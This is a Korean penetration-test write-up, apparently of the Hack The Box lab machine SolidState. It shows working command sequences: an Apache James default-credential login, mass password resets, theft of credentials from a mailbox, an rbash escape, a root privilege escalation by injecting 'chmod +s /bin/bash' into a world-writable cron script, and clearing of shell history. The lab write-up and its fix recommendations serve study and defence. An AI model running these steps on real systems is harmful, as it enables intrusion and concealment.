---
title: HTB_SOLIDSTATE_linux
date: 2026-12-14 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - linux
  - apache-james
  - default-credentials
  - rbash
  - cron
  - privilege-escalation
toc: true
---


대상 IP: 10.129.150.234
날짜: 2026.12.14

---

## 1.0 Report – High-Level Summary

HTB_SolidState(10.129.150.234)를 대상으로 모의해킹을 수행하였다. 대상 시스템은 메일 서비스를 운영하고 있었으며, 메일 서버(Apache James 2.3.2)의 **원격 관리 콘솔의 자격증명(root/root)이 기본값으로 설정**되어 있었다. 이 관리 콘솔을 통해 임의 사용자의 비밀번호를 변경할 수 있었고, 변경한 계정으로 메일함에 접근하여mindy에게 발송된 메일에서 **SSH 접속용 평문 자격증명**을 획득하였다. 해당 계정으로 SSH 접속 시 제한 셸(rbash)이 적용되어 있었으나, SSH 로그인 시점에 셸을 지정하는 방식으로 손쉽게 우회할 수 있었다. 이후 시스템 내부 열거 과정에서 **root가 주기적으로 실행하는 스크립트(`/opt/tmp.py`)가 모든 사용자에게 쓰기 가능(권한 777)** 하도록 설정되어 있음을 확인하였고 이 스크립트에 권한 상승 코드를 삽입하여 최종적으로 **root 권한을 획득**하였다.

### 1.1 Report – Recommendations

| 취약점                                                      | 조치 방안                                                                                 |
| -------------------------------------------------------- | ------------------------------------------------------------------------------------- |
| James 원격 관리 콘솔(4555) 기본 자격증명(root/root) 사용               | 설치 직후 관리자 비밀번호를 변경하고, 4555 포트는 방화벽으로 외부 접근을 차단하여 내부 관리망에서만 접근하도록 제한.                  |
| Apache James 2.3.2 구버전 사용 (CVE-2015-7611 등 다수 취약점)       | 유지보수가 종료된 James 2.3.2를 최신 버전으로 업데이트.                                                  |
| 메일 본문에 SSH 평문 자격증명 저장·전송                                 | 초기 비밀번호를 평문으로 전달하지 않고 안전하게(1회용 링크, 비밀번호 관리도구)전달. <br>최초 로그인 시 비밀번호 강제 변경.             |
| 관리 콘솔에서 임의 계정 비밀번호 재설정 가능                                | 관리 기능에 대한 접근 통제 강화 및 비밀번호 재설정 이력에 대한 감사.                                              |
| 제한 셸(rbash)만으로 접근 통제에 의존                                 | rbash는 우회 가능하므로 단독 보안 수단으로 신뢰하지 말고, 최소 권한 원칙을 적용한다.                                   |
| root cron이 실행하는 스크립트가 world-writable(`/opt/tmp.py`, 777) | 스크립트 소유자를 root로 두고 권한을 644(또는 755)로 최소화하여 일반 사용자의 수정 차단. <br>cron 실행 스크립트의 무결성 주기 점검. |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#nmap 빠른 스캔
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.150.234

#nmap 정밀 스캔
nmap -sC -sV -p 22,25,80,110,119,4555 -oN nmap/scan02.txt 10.129.150.234
```

```
#fuff 스캔
ffuf -u http://10.129.150.234/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```


#### Result

```
#nmap 정밀 스캔 결과
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 00:49 +0900
Stats: 0:00:34 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 33.33% done; ETC: 00:51 (0:01:05 remaining)
Stats: 0:06:00 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 95.83% done; ETC: 00:56 (0:00:05 remaining)
Nmap scan report for 10.129.150.234
Host is up (0.29s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.4p1 Debian 10+deb9u1 (protocol 2.0)
| ssh-hostkey: 
|   2048 77:00:84:f5:78:b9:c7:d3:54:cf:71:2e:0d:52:6d:8b (RSA)
|   256 78:b8:3a:f6:60:19:06:91:f5:53:92:1d:3f:48:ed:53 (ECDSA)
|_  256 e4:45:e9:ed:07:4d:73:69:43:5a:12:70:9d:c4:af:76 (ED25519)
25/tcp   open  smtp?
|_smtp-commands: Couldn't establish connection on port 25
80/tcp   open  http    Apache httpd 2.4.25 ((Debian))
|_http-server-header: Apache/2.4.25 (Debian)
|_http-title: Home - Solid State Security
110/tcp  open  pop3?
119/tcp  open  nntp?
4555/tcp open  rsip?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 418.43 seconds
```
```
#ffuf 스캔 결과  
        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.129.150.234/FUZZ
 :: Wordlist         : FUZZ: /usr/share/wordlists/dirb/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 404
________________________________________________

.htaccess               [Status: 403, Size: 298, Words: 22, Lines: 12, Duration: 296ms]
.htpasswd               [Status: 403, Size: 298, Words: 22, Lines: 12, Duration: 294ms]
.hta                    [Status: 403, Size: 293, Words: 22, Lines: 12, Duration: 299ms]
                        [Status: 200, Size: 7776, Words: 525, Lines: 180, Duration: 300ms]
assets                  [Status: 301, Size: 317, Words: 20, Lines: 10, Duration: 222ms]    <--[리소스 관련]
images                  [Status: 301, Size: 317, Words: 20, Lines: 10, Duration: 210ms]    <--[images 목록]
index.html              [Status: 200, Size: 7776, Words: 525, Lines: 180, Duration: 211ms]    <--[리다이렉트]
server-status           [Status: 403, Size: 302, Words: 22, Lines: 12, Duration: 216ms]
:: Progress: [4614/4614] :: Job [1/1] :: 187 req/sec :: Duration: [0:00:26] :: Errors: 0 ::
```

#### Analysis

| PORT | STATE | SERVICE | VERSION                                       |
| ---- | ----- | ------- | --------------------------------------------- |
| 22   | open  | ssh     | OpenSSH 7.4p1 Debian 10+deb9u1 (protocol 2.0) |
| 25   | open  | smtp?   |                                               |
| 80   | open  | http    | Apache httpd 2.4.25 ((Debian))                |
| 110  | open  | pop3?   |                                               |
| 119  | open  | nntp?   |                                               |
| 4555 | open  | rsip?   |                                               |

>분석: 미확인 포트들이 다수 존재하며 서비스가 확실한 포트는 22번과 80번이다.
>따라서 4555 포트를 nc로 확인하면서 체크해보겠다. 

**개방 포트/서비스 버전 분석**

열린 포트 6개를 다음과 같이 분류할 수 있다.
- **22 (SSH)** — OpenSSH 7.4p1. 원격 접속 경로. 
- **80 (HTTP)** — Apache 2.4.25. "Solid State Security"라는 기업 소개용 정적 페이지. ffuf 디렉터리 퍼징 결과 `assets`, `images` 등만 노출되고 로그인 폼이나 동적 기능은 발견되지 않았다.
- **25 / 110 / 119 / 4555** — 25(SMTP 발신), 110(POP3 수신), 119(NNTP), 4555는 서로 동떨어진 서비스가 아니라 **하나의 메일 서버가 함께 여는 포트군**일 가능성이 높다. 특히 **4555는 Apache James 메일 서버의 Remote Administration Tool** 기본 포트로, 일반적인 서비스에서는 보기 드문 포트다.

nmap이 25/110/119/4555를 `smtp?`, `pop3?`, `nntp?`, `rsip?` 처럼 **물음표**로 표기한 것은, 포트 번호에 대응하는 추정 서비스명만 붙였을 뿐 배너 기반 버전 식별에 실패했음을 의미한다. 따라서 이 포트들은 **수동(nc/telnet)으로 배너를 직접 확인**해야 하며, 가장 특이한 **4555번을 우선 조사 대상**으로 선정했다.

### 2.2 Report – Service Enumeration

#### Execution

```
#netcat 실행
nc -nv 10.129.150.234 4555
```

#### Result

```
#netcat 결과
JAMES Remote Administration Tool 2.3.2    <--[Apache James Server]
(UNKNOWN) [10.129.150.234] 4555 (?) open
JAMES Remote Administration Tool 2.3.2
Please enter your login and password
Login id:
root    <--[기본 root id]
Password:
root    <--[기본 root password]
Welcome root. HELP for a list of commands

```

Apache James 2.3.2 vulnerability
![](/assets/img/solidstate/05_james_exploit2.png)
> Apache James administrator의 default id와 password가 루트임을 확인했다.
> 레퍼런스: https://www.exploit-db.com/docs/english/40123-exploiting-apache-james-server-2.3.2.pdf

> 분석: 4555번 배너로 **Apache James Remote Administration Tool 2.3.2**임을 확인했다. James 2.3.2는 설치 시 관리자 계정이 `root/root`로 설정되며 실제로 기본 자격증명이 그대로 유효하여 관리자 세션 획득에 성공했다. 이는 전형적인 "기본 자격증명 미변경(CWE-1392)" 취약점에 해당된다.

#### Analysis

| VERSION            | EXPLOIT NAME                                                       | CVE                | EDB-ID       |
| ------------------ | ------------------------------------------------------------------ | ------------------ | ------------ |
| Apache James 2.3.2 | JAMES Remote Administration Tool – Default Credentials (root/root) | CWE-1392 (기본 자격증명) | 40123 (docs) |
| Apache James 2.3.2 | Apache James Server 2.3.2 – Insecure User Creation (RCE, 미사용)      | CVE-2015-7611      | 35513        |
| `/opt/tmp.py`      | World-writable cron script run by root (Privilege Escalation)      | CWE-732 (권한 설정 오류) | N/A (설정 오류)  |

**CVE-2015-7611 (본 평가에서는 미사용)**
- Description: 
	Apache James Server 2.3.2는 관리 콘솔에서 사용자 계정 생성 시 사용자명(username)을 적절히 검증하지 않아, 경로 조작이 가능한 계정명을 통해 임의 파일 쓰기 및 원격 코드 실행(RCE)으로 이어질 수 있다.
- Prerequisites: 
	관리 콘솔(4555) 접근 권한(기본 자격증명으로 충족), 대상 사용자의 메일 수신/큐 처리 트리거.
- Reference: https://www.exploit-db.com/exploits/35513 , https://www.exploit-db.com/docs/english/40123-exploiting-apache-james-server-2.3.2.pdf
- 비고: 
	본 평가에서는 RCE 익스플로잇 대신, 기본 자격증명으로 관리 콘솔을 장악한 뒤 비밀번호 재설정 → 메일 열람 → SSH 자격증명 확보 경로를 사용했다.

**권한 상승 — `/opt/tmp.py` (설정 오류)**
- Description: 
	root 소유이자 root cron으로 주기 실행되는 Python 스크립트가 world-writable(777)로 설정, 일반 사용자가 스크립트 내용을 임의로 변경할 수 있다. 공격자는 이 스크립트에 권한 상승 코드를 삽입하여 root가 대신 실행하게 만들 수 있다.
- Prerequisites: 
	대상 스크립트에 대한 쓰기 권한, 해당 스크립트를 실행하는 root cron 작업이 존재.
- Reference: 
	CWE-732 (Incorrect Permission Assignment for Critical Resource)

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- Apache James 2.3.2 원격 관리 콘솔(4555)의 기본 자격증명(root/root) 사용 및 메일 본문 내 평문 SSH 자격증명 노출 → 최종 권한 상승은 world-writable root cron 스크립트(`/opt/tmp.py`)

**System Vulnerable:** 
- 10.129.150.234 (SolidState) — Apache James 2.3.2 / Debian, OpenSSH 7.4p1

**Vulnerability Explanation:** 
- 관리 콘솔이 기본 자격증명으로 설정되어 있었고 이를 통해 임의 계정 비밀번호를 재설정하여 메일함에 저장된 평문 SSH 자격증명을 탈취할 수 있었다. 접속 후 적용된 제한 셸(rbash)은 로그인 시 셸 지정 방식으로 우회가 가능했으며, root가 실행하는 스크립트의 권한 설정 오류로 인해 사용자 권한에서 root 권한으로의 상승이 가능했다.

**Privilege Escalation Vulnerability:** 
- `/opt/tmp.py`가 root 소유이면서 권한 777(world-writable)로 설정되고 root cron으로 주기 실행됨(CWE-732). 공격자가 삽입한 `chmod +s /bin/bash`가 root 권한으로 실행되어 SUID 셸을 획득.

**Vulnerability Fix:** 
- (1) James 관리자 비밀번호 변경 및 4555 외부 차단, (2) James 2.3.2 업그레이드/교체, (3) 메일 평문 자격증명 전송 중단 및 초기 비밀번호 강제 변경, (4) `/opt/tmp.py` 권한을 644로, 소유자 root 전용 쓰기로 제한, (5) rbash 단독 의존 지양 및 최소 권한 적용.

**Severity(CVSS v3.1에 근거):** 
- `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` → 9.8 (Critical)
- 인증 없이 외부에서 시스템 최고 권한(root) 탈취 가능.

#### 초기 침투 (Initial Access)

Service Enumeration에서 확인한 James 기본 자격증명(root/root)으로 관리 콘솔에 로그인하여 사용자 비밀번호를 재설정하고, 메일함에서 SSH 자격증명을 확보해 로그인한 뒤 user 플래그를 획득했다. 접속 시 적용된 rbash는 로그인 시점에 일반 셸을 지정해 우회하였다.

```
#root 접속으로 userpassword 변경
Welcome root. HELP for a list of commands
ls
Unknown command ls
pwd
Unknown command pwd
help
Currently implemented commands:
help                                    display this help
listusers                               display existing accounts
countusers                              display the number of existing accounts
adduser [username] [password]           add a new user
verify [username]                       verify if specified user exist
deluser [username]                      delete existing user
setpassword [username] [password]       sets a user's password
setalias [user] [alias]                 locally forwards all email for 'user' to 'alias'
showalias [username]                    shows a user's current email alias
unsetalias [user]                       unsets an alias for 'user'
setforwarding [username] [emailaddress] forwards a user's email to another email address
showforwarding [username]               shows a user's current email forwarding
unsetforwarding [username]              removes a forward
user [repositoryname]                   change to another user repository
shutdown                                kills the current JVM (convenient when James is run as a daemon)
quit                                    close connection
listusers
Existing accounts 5
user: james
user: thomas
user: john
user: mindy
user: mailadmin
setpassword james 1234
Password for james reset
setpassword thomas 1234
Password for thomas reset
setpassword john 1234
Password for john reset
setpassword mindy 1234
Password for mindy reset
setpassword miladmin 1234
No such user miladmin    <--[오타, 존재하지 않음]
setpassword mailadmin 1234
Password for mailadmin reset
```
> **설명:** root로 접속하여 기본적인 명령어를 실행했으나 작동되지 않아 HELP로 명령어를 검색했다. 
> 그 결과 존재하는 users list를 확인할 수 있었고 비밀번호도 변경이 가능하였다. 
> 관리 콘솔 자체는 메일 본문을 직접 보여주지 않으므로, **각 계정의 비밀번호를 임의 값(1234)으로 재설정**한 뒤 POP3(110)로 로그인하여 메일함을 확인했다. 

```
telnet으로 110 POP3 접속
telnet 10.129.150.234 110
Trying 10.129.150.234...
Connected to 10.129.150.234.
Escape character is '^]'.
+OK solidstate POP3 server (JAMES POP3 Server 2.3.2) ready 
USER mindy
+OK
PASS 1234
+OK Welcome mindy
LIST
+OK 2 1945
1 1109
2 836
```
```
#mindy 메일 내용
RETR 1
+OK Message follows
Return-Path: <mailadmin@localhost>
Message-ID: <5420213.0.1503422039826.JavaMail.root@solidstate>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Transfer-Encoding: 7bit
Delivered-To: mindy@localhost
Received: from 192.168.11.142 ([192.168.11.142])
          by solidstate (JAMES SMTP Server 2.3.2) with SMTP ID 798
          for <mindy@localhost>;
          Tue, 22 Aug 2017 13:13:42 -0400 (EDT)
Date: Tue, 22 Aug 2017 13:13:42 -0400 (EDT)
From: mailadmin@localhost
Subject: Welcome

Dear Mindy,
Welcome to Solid State Security Cyber team! We are delighted you are joining us as a junior defense analyst. Your role is critical in fulfilling the mission of our orginzation. The enclosed information is designed to serve as an introduction to Cyber Security and provide resources that will help you make a smooth transition into your new role. The Cyber team is here to support your transition so, please know that you can call on any of us to assist you.

We are looking forward to you joining our team and your success at Solid State Security. 

Respectfully,
James
.
RETR 2
+OK Message follows
Return-Path: <mailadmin@localhost>
Message-ID: <16744123.2.1503422270399.JavaMail.root@solidstate>
MIME-Version: 1.0
Content-Type: text/plain; charset=us-ascii
Content-Transfer-Encoding: 7bit
Delivered-To: mindy@localhost
Received: from 192.168.11.142 ([192.168.11.142])
          by solidstate (JAMES SMTP Server 2.3.2) with SMTP ID 581
          for <mindy@localhost>;
          Tue, 22 Aug 2017 13:17:28 -0400 (EDT)
Date: Tue, 22 Aug 2017 13:17:28 -0400 (EDT)
From: mailadmin@localhost
Subject: Your Access

Dear Mindy,


Here are your ssh credentials to access the system. Remember to reset your password after your first login. 
Your access is restricted at the moment, feel free to ask your supervisor to add any commands you need to your path. 

username: mindy
pass: P@55W0rd1!2@    <--[SSH 접속용 평문 자격증명]

Respectfully,
James
```
> 메일의 내용을 모두 확인한 결과 ssh에 접근할 수 있는 mindy의 자격증명(두 번째 메일("Your Access") **SSH 접속용 평문 자격증명(mindy / P@55W0rd1!2@)**)을 확인할 수 있었다.

ssh 로그인 및 user flag 획득
![](/assets/img/solidstate/06_user_flag.png)

```
#명령어 실행 불가
mindy@solidstate:~$ cd ..
-rbash: cd: restricted
mindy@solidstate:~$ whoami
-rbash: whoami: command not found
mindy@solidstate:~$ sudo -l
-rbash: sudo: command not found
```

rbash 설명
![](/assets/img/solidstate/07_rbash_turn_off_tip.png)
> **설명:** gnu의 설명서에 의하면 rbash(제한 셸)는 사용자가 **대화형으로 입력하는 명령**에 대해서만 제약(`cd` 금지, `/`가 포함된 경로 실행 금지, PATH·SHELL 변경 금지, 출력 리다이렉트 금지 등)을 적용한다. 하지만 공식 문서에 따르면 **rbash가 셸 스크립트를 실행할 때에는, 그 스크립트를 실행하기 위해 생성되는 하위 셸에서 모든 제약이 해제**된다는 설명이 있었다. 즉 "스크립트/하위 프로세스 안으로 진입하면 제약이 사라진다"는 특성이 있고 이 점이 rbash 우회의 핵심 원리이다. 실제로 mindy 접속 직후 `cd ..`, `whoami`, `sudo -l`이 모두 `restricted`/`command not found`로 차단되어 제한 셸 환경임이 확인되었다.
> 레퍼런스: https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html

Bypassing rbash와 그 결과
```
$ ssh mindy@10.129.150.234 -t "bash --noprofile"    <--[로그인 시 일반 셸 지정으로 rbash 우회]
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
mindy@10.129.150.234's password: 
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ ls
bin  user.txt
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ pwd
/home/mindy
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ sudo -l
bash: sudo: command not found
```
> **분석:** rbash를 bypassing 하는 여러 방법 중 ssh에 로그인을 하면서 우회할 수 있는 방법을 찾을 수 있었다. 
> `-t` 옵션으로 강제 TTY를 할당하고, 로그인 직후 실행할 셸로 `bash --noprofile`을 지정하면 **rbash가 적용되기 전에 일반 bash가 바로 실행**된다. `--noprofile`은 제한을 걸던 프로파일 스크립트(`.bash_profile`, `.bashrc` 등)를 건너뛰게 하여 일반 셸을 확보한다. 그 결과 `cd`, `pwd` 등 기본 명령이 정상 동작하는 셸을 얻었다(`sudo`는 설치되지 않아 사용 불가).
> 레퍼런스: https://www.hackingarticles.in/multiple-methods-to-bypass-restricted-shell/, https://hacktricks.wiki/en/linux-hardening/main-system-information/escaping-from-limited-bash.html

#### 권한 상승 (Privilege Escalation)

앞서 확보한 셸에서 시작한다. 안정적인 셸 확보 후 내부 열거로 권한 상승 벡터(`/opt/tmp.py`)를 식별하고, 해당 스크립트에 SUID 부여 코드를 삽입한 뒤 root cron 실행을 기다려 SUID 셸을 획득하였다.

```
#post-exploitation enumeration
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ id
uid=1001(mindy) gid=1001(mindy) groups=1001(mindy)    <--[특이 그룹 없음]

----> 그룹 기반 벡터 제외, root 실행파일 검색
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ find / -writable -type f 2>/dev/null | grep -v -E '/proc|/sys'
/opt/tmp.py
^C
${debian_chroot:+($debian_chroot)}mindy@solidstate:~$ cd /opt
${debian_chroot:+($debian_chroot)}mindy@solidstate:/opt$ ls
james-2.3.2  tmp.py
${debian_chroot:+($debian_chroot)}mindy@solidstate:/opt$ ls -la
total 16
drwxr-xr-x  3 root root 4096 Aug 22  2017 .
drwxr-xr-x 22 root root 4096 May 27  2022 ..
drwxr-xr-x 11 root root 4096 Apr 26  2021 james-2.3.2
-rwxrwxrwx  1 root root  105 Aug 22  2017 tmp.py    <--[mod 777, world-writable]
```
> **분석:** `id` 결과 mindy는 `docker`, `lxd`, `disk`, `sudo` 등 권한 상승에 악용되는 특수 그룹에 전혀 속하지 않았다. 이에 따라 그룹 기반 벡터는 소거하고, "일반 사용자가 쓸 수 있으면서 root가 실행할 가능성이 있는 파일"을 찾기 위해 `find / -writable -type f`로 쓰기 가능 파일을 탐색하였다. 그 결과 **root 소유이면서 권한이 777(`-rwxrwxrwx`)로 설정된 `/opt/tmp.py`** 를 발견했다.

```
#tmp.py 내용
#!/usr/bin/env python
import os
import sys
try:
     os.system('rm -r /tmp/* ')
except:
     sys.exit()
     

```
> **분석:** 원본 스크립트는 `/tmp` 디렉터리의 내용을 주기적으로 삭제하는 내용이다. 하지만 다음과 같은 취약점을 갖는다.
> 	1. 파일의 권한이 **world-writable(777)**
> 	2. **root 권한으로 주기 실행**
> 위 두 개의 취약점은 권한 상승 경로가 될 수 있다. 

tmp.py 파일 수정
```
#변경된 코드
#!/usr/bin/env python
import os
import sys
try:
     os.system('chmod +s /bin/bash ; rm -r /tmp/* ')    <--[SUID 부여 코드 삽입]
except:
     sys.exit()
     

```
> **코드 분석:** `os.system()`에 전달하는 셸 명령만 교체했다.
> - `chmod +s /bin/bash` : `/bin/bash`에 **SUID/SGID 비트**를 부여한다. 원래 `chmod +s`는 root만 수행할 수 있으나, 이 스크립트를 root cron이 실행해 명령이 root 권한으로 실행된다. 
> - `;` : 세미콜론으로 두 명령을 이어 붙여, 앞의 chmod와 뒤의 원래 청소 기능(`rm -r /tmp/*`)을 **모두 실행**하도록 했다. 원래 기능을 그대로 유지한 이유는`/tmp` 상태 변화나 로그를 통해 이상을 감지할 수 있기 때문이다.

```
#루트권한 획득
bash-4.4$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1265272 May 15  2017 /bin/bash    <--[SUID 비트(s) 적용 확인]
bash-4.4$ /bin/bash -p
bash-4.4# cd /
bash-4.4# ls
bin   dev  home        initrd.img.old  lost+found  mnt  proc  run   srv  tmp  var      vmlinuz.old
boot  etc  initrd.img  lib             media       opt  root  sbin  sys  usr  vmlinuz
bash-4.4# cd root
bash-4.4# ls
root.txt
bash-4.4# cat root.txt
<root flag 내용>
bash-4.4# 
```
> **분석:** cron 실행 주기(3분) 이후 `ls -la /bin/bash`로 권한을 확인하니 `-rwsr-sr-x`로 **SUID 비트(`s`)가 적용**되어 있었다. 이후 **`-p`(privileged) 옵션으로 새 셸을 실행**해 권한을 유지한 채 `euid=0`을 확보했다. `/bin/bash -p` 실행 후 프롬프트가 `#`로 바뀌며 root 권한을 획득했고, `/root/root.txt`를 확인했다.

**Proof:**

```
$ cat root.txt / proof.txt
<flag 내용 — 공란>

$ cat user.txt / local.txt
<flag 내용 — 공란>
```


### 2.4 Report – House Cleaning

침투 완료 후, 시스템에 남긴 변경 사항을 원상 복구하여 흔적을 정리하였다. 복구 순서는 원본 스크립트`/opt/tmp.py`를 먼저 복구한 뒤, `/bin/bash` 권한을 되돌리는 순서로 진행했다.

```
#1. tmp.py 롤백
bash-4.4# cd /opt
bash-4.4# vi tmp.py
bash-4.4# cat tmp.py
#!/usr/bin/env python
import os
import sys
try:
     os.system('rm -r /tmp/* ')
except:
     sys.exit()    

#2. /bin/bash 권한 변경 (스크립트 복구 후 SUID 제거)
bash-4.4# chmod 755 /bin/bash
bash-4.4# ls -la /bin/bash
-rwxr-xr-x 1 root root 1265272 May 15  2017 /bin/bash

#3. 기록 삭제
bash-4.4# history -c
bash-4.4# cat /dev/null > ~/.bash_history    <--[내용은 없지만 명령어 실행]
bash-4.4# > ~/.bash_history    
bash-4.4# > /home/mindy/.bash_history         <--[경유 계정 기록도 정리]
```

---

## Debrief (참고용)

- **`?`는 추가 조사 실행**: nmap이 서비스를 `smtp?`, `rsip?`처럼 물음표로 표기한 것은 자동 식별 실패를 뜻하며, 수동 배너 그래빙(nc/telnet)으로 반드시 다시 확인해야한다.
- **열거의 우선순위(싼 것부터)**: 권한 상승 단계에서 `id`·cron 파일 읽기·SUID 검색처럼 비용이 낮은 확인부터 수행하고, pspy·linpeas 같은 도구 업로드는 그 다음에 두는 순서가 효율적이다.
- **신뢰 경계 위반**: 낮은 권한 사용자가 수정 가능한 파일을 높은 권한이 실행하는 구조가 권한 상승까지 이어졌다.
- **SUID와 `-p`의 구분**: SUID가 걸렸다고 즉시 root가 되는 것이 아니라, `/bin/bash -p`로 권한을 유지한 채 셸을 띄워야 `euid=0`이 확보된다. 
